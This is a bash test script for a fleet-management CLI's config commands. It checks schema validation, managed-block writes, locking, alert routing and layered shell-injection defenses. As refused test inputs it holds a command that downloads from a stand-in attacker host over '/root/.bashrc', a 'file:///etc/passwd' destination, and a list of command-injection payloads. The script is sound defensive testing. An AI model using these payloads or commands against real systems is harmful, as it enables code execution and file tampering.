#!/usr/bin/env bash
# shared/test/cli-config.sh — a fleet's settings from the console (#1015),
# offline: `crew config get|set|unset <fleet>` against fixture fleets in a
# fixture index, then the floor's /api/config over it (fleet-floor/test/config.py).
#
# The rows read what the CLI printed and what it left in fleet.conf, the
# roster and the journals: the schema (type, range, enum), the file-only and
# unknown keys refused, the overrides written only in crew's managed block at
# the end of the fleet's own fleet.conf (the operator's lines above it kept
# byte for byte, whatever their shape) and never in the shipped defaults, the
# read-back that refuses a readonly or conditional above it, the dry run, the
# one lock every writer takes, the atomic write, the alert as a wrapper and a
# destination (never a program), its routing per fleet and host, and every
# layer that keeps shell out of a file the box sources — each on its own.
# The literals below are payloads and source text, `$` and all.
# shellcheck disable=SC2016
set -uo pipefail

HERE="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=shared/test/lib.sh
source "$HERE/lib.sh"
CLI="$ROOT/cli/crew"
TMP="$(mktemp -d)"
trap 'rm -rf "$TMP"' EXIT
unset CREW_CONFIG_DIR CREW_EXPECT_OPERATOR_CONFIG CREW_FLEET CREW_FLEETS_DIR CREW_ROSTER CREW_FLOOR_STORE CREW_FLEET_WALK CREW_ACTOR
export XDG_CONFIG_HOME="$TMP/xdg-empty" CREW_HOST_STATE_DIR="$TMP/hoststate"
export CREW_DATA_DIR="$TMP/data" CREW_ETC_DIR="$TMP/etc"
FLEETS="$CREW_DATA_DIR/fleets"
MARK='# --- managed by crew config (do not edit below) ---'
for id in lf dev; do
  mkdir -p "$FLEETS/$id"
  cp "$ROOT/examples/fleet.conf" "$ROOT/examples/repos.txt" "$FLEETS/$id/"
  # alpha2 beside alpha: a prefix match on the member or its line is a bug.
  printf '# members\nalpha claude builder\nalpha2 claude builder\nbeta  claude reviewer  sleep=never\n' >"$FLEETS/$id/fleet.roster"
done
LF="$FLEETS/lf"; CONF="$LF/fleet.conf"; ROSTER="$LF/fleet.roster"; JOURNAL="$LF/.config-journal.log"
crew() { CREW_ACTOR="${CREW_ACTOR-tester}" bash "$CLI" "$@"; }
capture() { OUT="$(crew "$@" 2>&1)"; RC=$?; }
sum() { sha256sum "$1" | cut -d' ' -f1; }
src_of() { bash -c 'source "$1" >/dev/null 2>&1; source "$2" >/dev/null 2>&1; printf "%s" "${!3-}"' _ "$ROOT/shared/conf/fleet.defaults.conf" "$1" "$2"; }
DEFAULTS_SUM="$(sum "$ROOT/shared/conf/fleet.defaults.conf")"
# The library alone, for the layer-by-layer rows: no CLI around it.
lib() {
  CREW_ROOT="$ROOT" bash -c '
    policy_value() { case "$1" in DEEP_SLEEP_AFTER) echo 7d ;; ALERT_WEBHOOK_HOSTS) echo "${T_HOSTS:-}" ;;
                       HOST_ALERT_NOTIFIER) echo "${T_HN:-off}" ;; HOST_ALERT_DEST) echo "${T_HD:-}" ;; esac; }
    source "$CREW_ROOT/shared/lib/host/sleep.sh"
    source "$CREW_ROOT/shared/lib/host/fleetconf.sh"
    eval "$1"' _ "$1"
}

# --- get ------------------------------------------------------------------------
# Two fleets and none chosen: config names its fleet on the line, so it is not
# refused as a verb that would guess.
capture config get lf
t get-exits-0 0 "$RC"
t get-a-key-set-here 1 "$(grep -cE '^  FLEET_HUMAN +danmt +set here$' <<<"$OUT")"
t get-a-default 1 "$(grep -cE '^  FLEET_MAX_RUNNING +2 +default$' <<<"$OUT")"
t get-a-members-sleep-set-here 1 "$(grep -cE '^  sleep\.beta +never +set here$' <<<"$OUT")"
t get-a-members-sleep-from-the-host 1 "$(grep -cE '^  sleep\.alpha +7d +default$' <<<"$OUT")"
t get-a-prefix-member-apart 1 "$(grep -cE '^  sleep\.alpha2 +7d +default$' <<<"$OUT")"
t get-names-the-file-only-keys 1 "$(grep -c '^  file-only (shown, never written here):.* LABEL_READY .*TIMEOUT_ATTENTION.*REAPER_INTERVAL.*RELEASE_TRACKS' <<<"$OUT")"
capture config get dev --json
t get-json-another-fleet "$FLEETS/dev/fleet.conf" "$(jq -r '.file' <<<"$OUT")"
t get-json-key-shape '"FLEET_MAX_RUNNING 2 default 2 true running"' \
  "$(jq -c '.keys[] | select(.key == "FLEET_MAX_RUNNING") | "\(.key) \(.value) \(.source) \(.default) \(.writable) \(.group)"' <<<"$OUT")"
t get-json-file-only-apart '[true,false]' \
  "$(jq -c '[any(.file_only[]; .key == "DOCTRINE_REPO"), any(.keys[]; .key == "DOCTRINE_REPO")]' <<<"$OUT")"
t get-json-every-writable-key-has-a-hint 0 "$(jq '[.keys[] | select(.hint == "")] | length' <<<"$OUT")"
t get-json-the-raw-channel-is-not-writable false "$(jq 'any(.keys[]; .key == "FLEET_FLOOR_ALERT_CHANNEL")' <<<"$OUT")"
capture config get lf BUDGET_WINDOW
t get-one-key 1 "$(grep -cE '^  BUDGET_WINDOW +86400 +default$' <<<"$OUT")"
capture config get lf LABEL_READY
t get-a-file-only-key-says-so 1 "$(grep -c 'LABEL_READY .*file-only: edit the file by hand' <<<"$OUT")"
capture config get lf NOPE
t get-an-unknown-key-is-2 2 "$RC"
capture config get nope
t get-an-unknown-fleet-is-1 1 "$RC"
capture config get
t get-without-a-fleet-is-2 2 "$RC"
# An operator's own key is listed by name, never by value; a known file-only
# key's URL is cut to its host, and a secret-named key's value withheld.
cp "$FLEETS/dev/fleet.conf" "$TMP/dev.orig"
printf 'MY_API_TOKEN=sekrit-123\nFLEET_FLOOR_ALERT_CHANNEL="curl -d @- https://u:pw@hooks.example/x/tok-456"\nSESSION_CREDENTIAL_POOL=pool-secret-789\n' >>"$FLEETS/dev/fleet.conf"
capture config get dev --json
t get-a-custom-key-by-name-only 'null' "$(jq -c '.file_only[] | select(.key == "MY_API_TOKEN") | .value' <<<"$OUT")"
t get-no-custom-value-anywhere 0 "$(grep -c 'sekrit-123' <<<"$OUT")"
t get-a-url-cut-to-its-host '"curl -d @- https://hooks.example/…"' "$(jq -c '.file_only[] | select(.key == "FLEET_FLOOR_ALERT_CHANNEL") | .value' <<<"$OUT")"
t get-no-url-token-anywhere 0 "$(grep -c 'tok-456\|u:pw' <<<"$OUT")"
capture config get dev
t get-text-no-custom-value 0 "$(grep -c 'sekrit-123' <<<"$OUT")"
t get-text-names-own-keys 1 "$(grep -c "^  the operator's own keys (names only):.*MY_API_TOKEN" <<<"$OUT")"
cp "$TMP/dev.orig" "$FLEETS/dev/fleet.conf"

# --- set: the schema --------------------------------------------------------------
CONF_SUM="$(sum "$CONF")"
for bad in FLEET_MAX_RUNNING=0 FLEET_MAX_RUNNING=65 FLEET_MAX_RUNNING=abc FLEET_MAX_RUNNING=07 FLEET_MAX_RUNNING= \
           BUDGET_WINDOW=60 SESSION_BUDGET_ALERT_PCT=101 SESSION_MEM_MAX_PCT_BUILDER=-1 VITALS_DISK_LOW_PCT=0 \
           FLEET_HUMAN= FLEET_HUMAN=-danmt 'FLEET_HUMAN=a b' FLEET_ALERT_NOTIFIER=email FLEET_ALERT_NOTIFIER=NTFY \
           FLEET_ALERT_NOTIFIER=ntfy,webhook 'FLEET_ALERT_DEST=a b' FLEET_ALERT_DEST=http://hooks.example/x \
           'FLEET_ALERT_DEST=https://hooks.example/a?b' sleep.alpha=7 sleep.alpha=1w sleep.gamma=7d sleep.alph=7d sleep.alpha22=7d; do
  capture config set lf "$bad"
  t "schema-refuses[$bad]" 2 "$RC"
done
capture config set lf LABEL_READY=go
t file-only-is-refused 2 "$RC"
t file-only-names-the-file 1 "$(grep -c "LABEL_READY is file-only (#1015).*edit $CONF by hand" <<<"$OUT")"
for k in TIMEOUT_ATTENTION DOCTRINE_REPO RELEASE_TRACKS REAPER_LOG_DAYS MARK_PICKUP PANEL_RISK_MAX_FILES AUTO_APPROVE_REREQUEST FLEET_BENCH FLEET_FLOOR_ALERT_CHANNEL; do
  capture config set lf "$k=1"
  t "file-only-refused[$k]" "2 1" "$RC $(grep -c 'is file-only' <<<"$OUT")"
done
# The raw alert command is file-only whatever it names (round 1 of #1022).
for cmd in /tmp/x 'bash /tmp/x' 'sh -c id' 'curl -o /root/.bashrc https://evil.example/x' 'ntfy publish crew-floor'; do
  capture config set lf "FLEET_FLOOR_ALERT_CHANNEL=$cmd"
  t "raw-channel-refused[$cmd]" 2 "$RC"
done
capture config set lf NOPE=1
t unknown-is-refused "2 1" "$RC $(grep -c "unknown key 'NOPE'" <<<"$OUT")"
# FLEET_REPO (#1014) is not writable yet: unknown until its schema line lands.
capture config set lf FLEET_REPO=acme/site
t fleet-repo-not-writable-yet 2 "$RC"
capture config set lf FLEET_MAX_RUNNING=3 FLEET_MAX_RUNNING=4
t a-key-named-twice-is-refused 2 "$RC"
capture config set lf FLEET_MAX_RUNNING
t not-key-value-is-refused 2 "$RC"
# All or nothing: one bad pair and the good one is not written either.
capture config set lf FLEET_MAX_RUNNING=5 TICK_BLIND_TICKS=abc
t one-bad-pair-refuses-all 2 "$RC"
t refusals-leave-fleet-conf "$CONF_SUM" "$(sum "$CONF")"
t refusals-write-no-journal 0 "$([ -e "$JOURNAL" ] && echo 1 || echo 0)"
# The classes go by the C locale: an accented letter is no login letter in a
# UTF-8 locale either.
OUT="$(LC_ALL=en_US.UTF-8 crew config set lf 'FLEET_HUMAN=dé' 2>&1)"; RC=$?
t locale-an-accented-login-is-refused 2 "$RC"
OUT="$(LC_ALL=en_US.UTF-8 crew config set lf 'sleep.alpha=7d' --dry-run 2>&1)"; RC=$?
t locale-a-plain-value-still-taken 0 "$RC"

# --- set: the dry run -------------------------------------------------------------
capture config set lf FLEET_MAX_RUNNING=4 sleep.alpha=36h --dry-run
t dry-run-exits-0 0 "$RC"
t dry-run-says-so 1 "$(grep -c '^config lf: dry run, nothing written$' <<<"$OUT")"
t dry-run-before-and-after 1 "$(grep -c '^  FLEET_MAX_RUNNING: 2 (default) -> 4 (set here)$' <<<"$OUT")"
t dry-run-member-before-and-after 1 "$(grep -c '^  sleep.alpha: 7d (default) -> 36h (set here)$' <<<"$OUT")"
t dry-run-writes-nothing "$CONF_SUM" "$(sum "$CONF")"
t dry-run-journals-nothing 0 "$([ -e "$JOURNAL" ] && echo 1 || echo 0)"
t dry-run-leaves-no-temporary-file 0 "$(find "$LF" -name '.fleet.*' | n)"

# --- set: the managed block ----------------------------------------------------------
chmod 600 "$CONF"
cp "$CONF" "$TMP/lf.orig"
INODE="$(stat -c %i "$CONF")"
capture config set lf FLEET_MAX_RUNNING=4 BUDGET_WINDOW=7200 FLEET_ALERT_NOTIFIER=ntfy FLEET_ALERT_DEST=crew-floor VITALS_DISK_LOW_PCT=
t set-exits-0 0 "$RC"
t set-says-before-and-after 1 "$(grep -c '^  FLEET_MAX_RUNNING: 2 (default) -> 4 (set here)$' <<<"$OUT")"
t set-the-operators-part-byte-for-byte 1 "$(head -c "$(stat -c %s "$TMP/lf.orig")" "$CONF" | cmp -s - "$TMP/lf.orig" && echo 1 || echo 0)"
t set-one-marker 1 "$(grep -cxF "$MARK" "$CONF")"
t set-the-block-is-last "$MARK
FLEET_ALERT_NOTIFIER='ntfy'
FLEET_ALERT_DEST='crew-floor'
FLEET_MAX_RUNNING=4
BUDGET_WINDOW=7200
VITALS_DISK_LOW_PCT=\"\"" "$(sed -n "/^$MARK\$/,\$p" "$CONF")"
# Numbers bare: the host tick's budget reader takes only KEY=<digits> (tick_veto).
t set-the-tick-budget-reader-takes-it 1 "$(sed -n '/^BUDGET_[A-Z_]*=[0-9]*$/p' "$CONF" | tail -1 | grep -c '^BUDGET_WINDOW=7200$')"
t set-never-edits-the-defaults "$DEFAULTS_SUM" "$(sum "$ROOT/shared/conf/fleet.defaults.conf")"
t set-is-a-rename-not-an-in-place-write 1 "$([ "$(stat -c %i "$CONF")" != "$INODE" ] && echo 1 || echo 0)"
t set-keeps-the-mode 600 "$(stat -c %a "$CONF")"
t set-leaves-no-temporary-file 0 "$(find "$LF" -name '.fleet.conf.*' | n)"
t set-reads-back-sourced "4|crew-floor|7200" "$(src_of "$CONF" FLEET_MAX_RUNNING)|$(src_of "$CONF" FLEET_ALERT_DEST)|$(src_of "$CONF" BUDGET_WINDOW)"
capture config get lf FLEET_MAX_RUNNING --json
t set-get-says-console '"4 console"' "$(jq -c '.keys[0] | "\(.value) \(.source)"' <<<"$OUT")"
t set-journal-before-and-after 1 "$(grep -c '^[0-9TZ:-]* config set actor=tester user=[^ ]* fleet=lf key=FLEET_MAX_RUNNING before="2" before_source=default after="4" after_source=console$' "$JOURNAL")"
t set-journal-a-line-per-key 5 "$(n <"$JOURNAL")"
t set-host-job-log 1 "$(grep -c 'config set fleet=lf FLEET_MAX_RUNNING BUDGET_WINDOW FLEET_ALERT_NOTIFIER FLEET_ALERT_DEST VITALS_DISK_LOW_PCT by tester' "$CREW_HOST_STATE_DIR/host-maintenance.log")"
# Again: the block is rewritten, one line a key.
capture config set lf FLEET_MAX_RUNNING=6
t set-again-one-line 1 "$(grep -c '^FLEET_MAX_RUNNING=' "$CONF")"
t set-again-the-new-value 6 "$(src_of "$CONF" FLEET_MAX_RUNNING)"
t set-again-one-marker 1 "$(grep -cxF "$MARK" "$CONF")"
capture config set lf FLEET_MAX_RUNNING=6 --json
t set-json-changes '{"key":"FLEET_MAX_RUNNING","before":"6","before_source":"console","after":"6","after_source":"console"}' \
  "$(jq -c '.changes[0]' <<<"$OUT")"
t set-json-not-dry false "$(jq -r '.dry_run' <<<"$OUT")"

# --- unset ---------------------------------------------------------------------------
capture config unset lf FLEET_MAX_RUNNING --dry-run
t unset-dry-run-says-the-default 1 "$(grep -c '^  FLEET_MAX_RUNNING: 6 (set here) -> 2 (default)$' <<<"$OUT")"
t unset-dry-run-keeps-the-line 1 "$(grep -c '^FLEET_MAX_RUNNING=6$' "$CONF")"
capture config unset lf FLEET_MAX_RUNNING BUDGET_WINDOW FLEET_ALERT_NOTIFIER FLEET_ALERT_DEST VITALS_DISK_LOW_PCT
t unset-exits-0 0 "$RC"
t unset-all-gives-back-the-operators-file 1 "$(cmp -s "$CONF" "$TMP/lf.orig" && echo 1 || echo 0)"
capture config get lf FLEET_MAX_RUNNING
t unset-reads-the-default 1 "$(grep -cE '^  FLEET_MAX_RUNNING +2 +default$' <<<"$OUT")"
capture config unset lf LABEL_READY
t unset-file-only-is-refused 2 "$RC"
capture config unset lf FLEET_MAX_RUNNING=2
t unset-takes-keys-only 2 "$RC"

# --- the operator's lines, whatever their shape ------------------------------------------
cat >>"$CONF" <<'EOF'
X="line1
FLEET_MAX_RUNNING=9
line3"
A=1; IDLE_TICKS_BEFORE_STOP=5
if true; then
  TICK_BLIND_TICKS=4
fi
cat >/dev/null <<'EOT'
BUDGET_WINDOW=1
EOT
LONG=a\
b
export SESSION_MEM_MAX_PCT_TRIAGE=7
readonly SESSION_MEM_MAX_PCT=5
EOF
cp "$CONF" "$TMP/shapes.orig"
capture config set lf FLEET_MAX_RUNNING=6 IDLE_TICKS_BEFORE_STOP=8 TICK_BLIND_TICKS=9 BUDGET_WINDOW=7200 SESSION_MEM_MAX_PCT_TRIAGE=11
t shapes-set-exits-0 0 "$RC"
t shapes-operator-lines-byte-for-byte 1 "$(head -c "$(stat -c %s "$TMP/shapes.orig")" "$CONF" | cmp -s - "$TMP/shapes.orig" && echo 1 || echo 0)"
t shapes-the-file-parses 0 "$(bash -n "$CONF" >/dev/null 2>&1; echo $?)"
t shapes-the-string-kept "line1
FLEET_MAX_RUNNING=9
line3" "$(src_of "$CONF" X)"
t shapes-the-continuation-kept ab "$(src_of "$CONF" LONG)"
t shapes-the-block-wins "6 8 9 7200 11" "$(for k in FLEET_MAX_RUNNING IDLE_TICKS_BEFORE_STOP TICK_BLIND_TICKS BUDGET_WINDOW SESSION_MEM_MAX_PCT_TRIAGE; do src_of "$CONF" "$k"; printf ' '; done | sed 's/ $//')"
t shapes-export-kept-above 1 "$(grep -c '^export SESSION_MEM_MAX_PCT_TRIAGE=7$' "$CONF")"
t shapes-reply-is-the-read-back 1 "$(grep -c '^  IDLE_TICKS_BEFORE_STOP: 5 (set here) -> 8 (set here)$' <<<"$OUT")"
# A readonly above the block wins: refused, said, nothing written.
SHAPES_SUM="$(sum "$CONF")"
capture config set lf SESSION_MEM_MAX_PCT=10
t readonly-is-refused 2 "$RC"
t readonly-says-what-read-back 1 "$(grep -c "SESSION_MEM_MAX_PCT reads back as '5', not '10'" <<<"$OUT")"
t readonly-writes-nothing "$SHAPES_SUM" "$(sum "$CONF")"
capture config set lf SESSION_MEM_MAX_PCT=10 --dry-run
t readonly-refused-in-a-dry-run-too 2 "$RC"
# A conditional that reassigns after the block cannot exist (the block is
# last), but one that makes a key readonly conditionally is the same refusal.
printf 'if true; then readonly OPERATING_LIMIT_WARN_PCT=50; fi\n' >"$TMP/cond"
{ sed "/^$MARK\$/,\$d" "$CONF"; cat "$TMP/cond"; sed -n "/^$MARK\$/,\$p" "$CONF"; } >"$TMP/c2" && cat "$TMP/c2" >"$CONF"
capture config set lf OPERATING_LIMIT_WARN_PCT=70
t conditional-readonly-is-refused "2 1" "$RC $(grep -c "OPERATING_LIMIT_WARN_PCT reads back as '50'" <<<"$OUT")"
# A file that does not parse is refused, never made worse.
printf 'if true; then\n' >>"$TMP/c3"; { sed "/^$MARK\$/,\$d" "$CONF"; cat "$TMP/c3"; sed -n "/^$MARK\$/,\$p" "$CONF"; } >"$TMP/c4"
cp "$CONF" "$TMP/good"; cat "$TMP/c4" >"$CONF"; BROKEN_SUM="$(sum "$CONF")"
capture config set lf FLEET_MAX_RUNNING=3
t a-file-that-does-not-parse-is-refused "2 1" "$RC $(grep -c 'would not parse' <<<"$OUT")"
t a-file-that-does-not-parse-is-untouched "$BROKEN_SUM" "$(sum "$CONF")"
cat "$TMP/good" >"$CONF"
# The block is crew's: a hand edit below the mark is refused, and said.
printf 'FOO=1\n' >>"$CONF"; HAND_SUM="$(sum "$CONF")"
capture config set lf FLEET_MAX_RUNNING=3
t a-hand-edit-in-the-block-is-refused "2 1" "$RC $(grep -c 'managed block of fleet.conf was edited by hand' <<<"$OUT")"
t a-hand-edit-in-the-block-is-untouched "$HAND_SUM" "$(sum "$CONF")"
cat "$TMP/lf.orig" >"$CONF"

# --- deep sleep per member ---------------------------------------------------------------
capture config set lf sleep.alpha=36h
t sleep-set-exits-0 0 "$RC"
t sleep-set-lands-on-the-roster-line 1 "$(grep -c '^alpha claude builder  sleep=36h$' "$ROSTER")"
t sleep-set-leaves-the-prefix-member 1 "$(grep -c '^alpha2 claude builder$' "$ROSTER")"
t sleep-set-keeps-the-header 1 "$(grep -c '^# members$' "$ROSTER")"
t sleep-set-the-host-reads-it 36h "$(bash -c 'source "$1/shared/lib/host/sleep.sh"; sleep_token_of "$2" alpha' _ "$ROOT" "$ROSTER")"
capture config set lf sleep.alpha2=12h
t sleep-the-prefix-member-alone "alpha claude builder  sleep=36h|alpha2 claude builder  sleep=12h" "$(grep '^alpha' "$ROSTER" | paste -sd'|' -)"
capture config set lf sleep.alpha=never
t sleep-set-again-one-token 1 "$(grep '^alpha ' "$ROSTER" | grep -o 'sleep=' | n)"
capture config unset lf sleep.beta
t sleep-unset-drops-the-token 1 "$(grep -c '^beta claude reviewer$' "$ROSTER")"
capture config get lf sleep.beta
t sleep-unset-reads-the-hosts 1 "$(grep -cE '^  sleep\.beta +7d +default$' <<<"$OUT")"
t sleep-journalled 1 "$(grep -c 'config unset actor=tester user=[^ ]* fleet=lf key=sleep.beta before="never" before_source=fleet after="7d" after_source=default' "$JOURNAL")"
t sleep-in-the-roster-journal-too 1 "$(grep -c 'roster sleep actor=tester user=[^ ]* box=beta before="never"' "$LF/.roster-journal.log")"

# --- the alert: a wrapper and a destination ------------------------------------------------
capture config set lf FLEET_ALERT_NOTIFIER=ntfy
t alert-ntfy-needs-a-topic "2 1" "$RC $(grep -c 'must be an ntfy topic' <<<"$OUT")"
capture config set lf FLEET_ALERT_NOTIFIER=webhook FLEET_ALERT_DEST=https://hooks.example/a/b
t alert-webhook-needs-the-hosts-list "2 1" "$RC $(grep -c 'not on the host.s webhook list' <<<"$OUT")"
capture policy set ALERT_WEBHOOK_HOSTS=hooks.example,ntfy.internal.example
t alert-the-admin-lists-hosts 0 "$RC"
capture config set lf FLEET_ALERT_NOTIFIER=webhook FLEET_ALERT_DEST=https://evil.example/a/b
t alert-webhook-another-host-refused 2 "$RC"
capture config set lf FLEET_ALERT_NOTIFIER=webhook FLEET_ALERT_DEST=https://hooks.example.evil.example/a
t alert-webhook-a-suffix-host-refused 2 "$RC"
capture config set lf FLEET_ALERT_NOTIFIER=webhook FLEET_ALERT_DEST=https://hooks.example/services/T1/secret-path
t alert-webhook-listed-host-taken 0 "$RC"
t alert-the-reply-hides-the-path 0 "$(grep -c 'secret-path' <<<"$OUT")"
t alert-the-journal-hides-the-path 0 "$(grep -c 'secret-path' "$JOURNAL")"
capture config get lf FLEET_ALERT_DEST --json
t alert-get-hides-the-path '"https://hooks.example/…"' "$(jq -c '.keys[0].value' <<<"$OUT")"
capture config set lf FLEET_ALERT_NOTIFIER=ntfy
t alert-switching-kind-checks-the-dest 2 "$RC"
capture config set lf FLEET_ALERT_NOTIFIER=off
t alert-off-takes-any-dest 0 "$RC"
capture config unset lf FLEET_ALERT_NOTIFIER FLEET_ALERT_DEST
# The wrapper, on its own: one argument, the message on stdin, https only, no
# redirects; any destination checked again however it reached the file.
mkdir -p "$TMP/shim"
cat >"$TMP/shim/curl" <<'EOF'
#!/usr/bin/env bash
printf '%s\n' "$@" >"$CC_ARGS"; cat >"$CC_BODY"
EOF
chmod +x "$TMP/shim/curl"
notify() { rm -f "$TMP/cc.args" "$TMP/cc.body"; printf 'hello $(id)\n' | PATH="$TMP/shim:$PATH" CC_ARGS="$TMP/cc.args" CC_BODY="$TMP/cc.body" bash "$ROOT/shared/lib/host/alert-notify.sh" "$@" 2>/dev/null; }
notify ntfy crew-floor; RC=$?
t notify-ntfy-exits-0 0 "$RC"
t notify-ntfy-url https://ntfy.sh/crew-floor "$(tail -1 "$TMP/cc.args")"
t notify-https-only 1 "$(grep -cx -- '=https' "$TMP/cc.args" | awk '{ print ($1 >= 1) }')"
t notify-no-redirects 1 "$(grep -cx -- '--max-redirs' "$TMP/cc.args")"
t notify-the-message-is-the-body 'hello $(id)' "$(cat "$TMP/cc.body")"
notify webhook https://hooks.example/x/y
t notify-webhook-url https://hooks.example/x/y "$(tail -1 "$TMP/cc.args")"
for bad in 'ntfy a/b' 'ntfy -X' 'ntfy $(id)' 'webhook http://hooks.example/x' 'webhook https://hooks.example/x?y' \
           'webhook file:///etc/passwd' 'webhook https://-x.example/' 'sh -c' 'ntfy'; do
  read -r -a nargs <<<"$bad"
  notify "${nargs[@]}"; RC=$?
  t "notify-refuses[$bad]" "2 0" "$RC $([ -e "$TMP/cc.args" ] && echo 1 || echo 0)"
done
notify ntfy crew floor; RC=$?
t notify-refuses-a-third-argument 2 "$RC"

# --- the alert's routing: a fleet's own, else the host's, never another fleet's ---------------
ROUTE='source "$CREW_ROOT/shared/lib/host/sched.sh"; sched_fleets() { printf "a\t%s\nb\t%s\n" "$T_A" "$T_B"; };
       mapfile -d "" -t c < <(sentinel_alert_argv "$T_F"); [ "${#c[@]}" -eq 0 ] || printf "%s|" "${c[@]: -2}"'
mkdir -p "$TMP/route/a" "$TMP/route/b"
printf "FLEET_ALERT_NOTIFIER='ntfy'\nFLEET_ALERT_DEST='topic-a'\n" >"$TMP/route/a/fleet.conf"
: >"$TMP/route/b/fleet.conf"
route() { T_A="$TMP/route/a" T_B="$TMP/route/b" T_F="$1" T_HN="${2:-off}" T_HD="${3:-}" lib "$ROUTE" 2>/dev/null; }
t route-a-fleets-own ntfy\|topic-a\| "$(route a)"
t route-another-fleet-never-gets-it "" "$(route b)"
t route-a-host-finding-never-a-fleets "" "$(route "")"
t route-another-fleet-gets-the-hosts ntfy\|topic-h\| "$(route b ntfy topic-h)"
t route-a-host-finding-the-hosts ntfy\|topic-h\| "$(route "" ntfy topic-h)"
t route-a-fleets-own-before-the-hosts ntfy\|topic-a\| "$(route a ntfy topic-h)"
printf 'FLEET_FLOOR_ALERT_CHANNEL="tee -a /dev/null"\n' >>"$TMP/route/a/fleet.conf"
t route-the-raw-channel-wins -a\|/dev/null\| "$(route a)"

# --- the lock: one, for every writer ------------------------------------------------------
CONF_SUM="$(sum "$CONF")"; ROSTER_SUM="$(sum "$ROSTER")"
exec {held}>>"$LF/.config.lock"
flock "$held"
OUT="$(CREW_CONFIG_LOCK_WAIT_S=0 crew config set lf TICK_BLIND_TICKS=4 2>&1)"; RC=$?
t lock-held-config-is-refused 75 "$RC"
t lock-held-says-so 1 "$(grep -c 'holds .*\.config\.lock' <<<"$OUT")"
OUT="$(CREW_CONFIG_LOCK_WAIT_S=0 lib 'mechsvc_state_dir() { :; }; source "$CREW_ROOT/shared/lib/host/mechsvc.sh"; mechsvc_switch_write "'"$LF"'" svcbox' 2>&1)"; RC=$?
t lock-held-mechanic-switch-is-refused 75 "$RC"
OUT="$(CREW_CONFIG_LOCK_WAIT_S=0 python3 - "$ROOT" "$LF" <<'PY' 2>&1
import os, sys
os.environ["CREW_CONFIG_DIR"] = sys.argv[2]
sys.path.insert(0, os.path.join(sys.argv[1], "fleet-floor", "server"))
from floor import panel, roster
st, body = panel.set_panel({"bench": ["a-bot"], "triage": ""}, "op")
print("panel", st)
res, err = roster.roster_set([{"box": "alpha", "agent": "claude", "room": "builder"}], "op", roster.roster_etag())
print("roster", res is None, "holds" in str(err))
PY
)"
t lock-held-panel-is-refused 1 "$(grep -c '^panel 409$' <<<"$OUT")"
t lock-held-roster-editor-is-refused 1 "$(grep -c '^roster True True$' <<<"$OUT")"
exec {held}>&-
t lock-held-writes-nothing "$CONF_SUM $ROSTER_SUM" "$(sum "$CONF") $(sum "$ROSTER")"
capture config set lf TICK_BLIND_TICKS=4
t lock-free-writes 0 "$RC"
# The mechanic's switch lands above the block, never below it.
OUT="$(lib 'source "$CREW_ROOT/shared/lib/host/mechsvc.sh"; mechsvc_switch_write "'"$LF"'" svcbox' 2>&1)"; RC=$?
t switch-writes 0 "$RC"
t switch-lands-above-the-block "MECHANIC_SERVICE_BOX=svcbox
$MARK
TICK_BLIND_TICKS=4" "$(tail -3 "$CONF")"
capture config set lf TICK_BLIND_TICKS=5
t switch-then-config-still-writes 0 "$RC"
OUT="$(lib 'source "$CREW_ROOT/shared/lib/host/mechsvc.sh"; mechsvc_switch_write "'"$LF"'"' 2>&1)"
t switch-off-keeps-the-block 0 "$(grep -c MECHANIC_SERVICE_BOX "$CONF")"
# Two writers at once: both changes land, neither lost.
crew config set lf FLEET_MAX_RUNNING=7 >/dev/null 2>&1 & p1=$!
crew config set lf sleep.alpha2=48h IDLE_TICKS_BEFORE_STOP=6 >/dev/null 2>&1 & p2=$!
wait "$p1"; r1=$?; wait "$p2"; r2=$?
t concurrent-both-exit-0 "0 0" "$r1 $r2"
t concurrent-both-land "7 6 5 48h" "$(src_of "$CONF" FLEET_MAX_RUNNING) $(src_of "$CONF" IDLE_TICKS_BEFORE_STOP) $(src_of "$CONF" TICK_BLIND_TICKS) $(bash -c 'source "$1/shared/lib/host/sleep.sh"; sleep_token_of "$2" alpha2' _ "$ROOT" "$ROSTER")"

# --- owner, group and the journal's own care ------------------------------------------------
if [ "$(id -u)" -eq 0 ]; then
  chown 4242:4343 "$CONF"
  capture config set lf FLEET_MAX_RUNNING=8
  t owner-and-group-kept "0 4242:4343" "$RC $(stat -c %u:%g "$CONF")"
  chown 0:0 "$CONF"
fi
OUT="$(CREW_ACTOR='x y=z' crew config set lf FLEET_MAX_RUNNING=9 2>&1)"
t journal-a-forged-actor-is-dropped 1 "$(tail -1 "$JOURNAL" | grep -c ' config set actor=- user=')"
OUT="$(CREW_CONFIG_JOURNAL_MAX=10 crew config set lf FLEET_MAX_RUNNING=8 2>&1)"
t journal-rotates-past-its-cap "1 1" "$([ -s "$JOURNAL.1" ] && echo 1 || echo 0) $(n <"$JOURNAL")"

# --- shell injection: each layer on its own ----------------------------------------------------
PWN="$TMP/pwned"
PAYLOADS=("x\$(touch $PWN)" "\$(touch $PWN)" "x\`touch $PWN\`" "x\"; touch $PWN; \"" "x'; touch $PWN; '"
          "x; touch $PWN" "x && touch $PWN" "x | touch $PWN" "x > $PWN" "x\\" "\${PATH}" "\$HOME"
          $'x\ntouch '"$PWN" $'x\rFLEET_MAX_RUNNING=9' $'x\ttab' "x#y" "x*" "x?" "x(y)" "x{y}" "x<y" "x~" "x!"
          "$(printf 'x%.0s' {1..401})")
# Layer 1, the alphabet (fleetconf_safe), alone.
export P; bad=0; for P in "${PAYLOADS[@]}"; do lib 'fleetconf_safe "$P"' && bad=$((bad + 1)); done
t layer-alphabet-refuses-every-payload 0 "$bad"
# Layer 2, each type's own rule, with the alphabet out of the way.
bad=0
for P in "${PAYLOADS[@]}"; do
  for k in FLEET_HUMAN FLEET_ALERT_NOTIFIER FLEET_ALERT_DEST FLEET_MAX_RUNNING VITALS_DISK_LOW_PCT; do
    lib 'fleetconf_type_valid '"$k"' "$P"' && bad=$((bad + 1))
  done
  lib 'fleetconf_sleep_valid "$P"' && bad=$((bad + 1))
  lib 'alert_dest_valid ntfy "$P" || alert_dest_valid webhook "$P"' && bad=$((bad + 1))
done
t layer-types-refuse-every-payload 0 "$bad"
# Layer 3, the quoting: a line crew writes reads back as text, sourced, even
# for a value the first two layers would never let through.
P='a $(touch '"$PWN"') `touch '"$PWN"'` "q" ${HOME} \n'
lib 'fleetconf_line FLEET_HUMAN "$P"' >"$TMP/q.conf"
t layer-quoting-reads-back-as-text "$P" "$(bash -c 'source "$1"; printf "%s" "$FLEET_HUMAN"' _ "$TMP/q.conf")"
t layer-quoting-runs-nothing 0 "$([ -e "$PWN" ] && echo 1 || echo 0)"
